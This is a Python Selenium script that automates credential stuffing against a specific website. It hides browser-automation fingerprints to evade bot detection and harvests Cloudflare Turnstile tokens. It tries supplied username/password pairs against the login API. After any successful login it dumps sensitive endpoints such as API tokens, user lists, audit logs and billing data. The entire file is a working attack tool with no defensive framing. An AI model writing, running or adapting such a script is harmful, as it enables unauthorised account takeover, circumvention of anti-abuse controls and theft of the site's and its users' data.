import os, json, time
from selenium import webdriver
from selenium.webdriver.chrome.options import Options

def out(s):
    print(s, flush=True)

def make_driver():
    o = Options()
    o.add_argument('--headless=new')
    o.add_argument('--no-sandbox')
    o.add_argument('--disable-dev-shm-usage')
    o.add_argument('--disable-gpu')
    o.add_argument('--window-size=1280,1000')
    o.add_argument('--lang=en-US')
    o.add_argument('--disable-blink-features=AutomationControlled')
    o.add_experimental_option('excludeSwitches', ['enable-logging','enable-automation'])
    o.add_experimental_option('useAutomationExtension', False)
    d = webdriver.Chrome(options=o)
    d.set_script_timeout(40)
    d.execute_cdp_cmd('Page.addScriptToEvaluateOnNewDocument', {'source': "Object.defineProperty(navigator,'webdriver',{get:()=>undefined})"})
    return d

JS_TOKEN = "var e=document.querySelector('input[name=\"cf-turnstile-response\"]'); return e?e.value:'';"
JS_LOGIN = """
var cb=arguments[arguments.length-1];
fetch('/api/login',{method:'POST',credentials:'include',headers:{'Content-Type':'application/json'},body:JSON.stringify({username:arguments[0],password:arguments[1],turnstile_token:arguments[2]})})
.then(async r=>{var t='';try{t=await r.text()}catch(e){} cb(r.status+'|'+t)}).catch(e=>cb('ERR '+e));
"""
JS_GET = """
var cb=arguments[arguments.length-1];
fetch(arguments[0],{method:'GET',credentials:'include'}).then(async r=>{var t='';try{t=await r.text()}catch(e){} cb(r.status+'|'+t.slice(0,6000))}).catch(e=>cb('ERR '+e));
"""
ENDPOINTS = ['/api/me','/api/session','/api/api-tokens','/api/accounts','/api/billing-accounts','/api/projects','/api/users','/api/audit-logs','/api/settlements','/api/domains','/api/proxies','/api/managers','/api/principals','/api/suppliers','/api/webhook-settings','/api/webhook-settings/logs']

def main():
    creds = json.loads(os.environ.get('CREDS') or '[]')
    delay = float(os.environ.get('DELAY') or '2')
    d = make_driver()
    out('chrome ok ' + str(d.capabilities.get('browserVersion')))
    try:
        for c in creds:
            u = c[0]; p = c[1]
            try:
                d.get('https://g.hotkey.top/')
            except Exception as e:
                out('NAV ERR %s' % e); time.sleep(3); continue
            tok = ''
            for i in range(60):
                time.sleep(0.5)
                try:
                    tok = d.execute_script(JS_TOKEN) or ''
                except Exception:
                    tok = ''
                if tok:
                    break
            out('TOKEN %s/%s len=%d tok=%s' % (u, p, len(tok), tok[:40]))
            if not tok:
                try:
                    out('WIDGET ' + (d.find_element('id','login-turnstile-widget').text or '')[:200])
                except Exception as e:
                    out('WIDGETERR ' + str(e))
                time.sleep(delay)
                continue
            res = d.execute_async_script(JS_LOGIN, u, p, tok)
            out('LOGIN %s/%s -> %s' % (u, p, str(res)[:300]))
            if str(res).startswith('200'):
                out('SUCCESS_CREDS ' + json.dumps([u, p]))
                for ep in ENDPOINTS:
                    try:
                        r = d.execute_async_script(JS_GET, ep)
                        out('EP %s -> %s' % (ep, str(r)[:6000]))
                    except Exception as e:
                        out('EPERR %s %s' % (ep, e))
            time.sleep(delay)
    finally:
        try:
            d.quit()
        except Exception:
            pass

main()
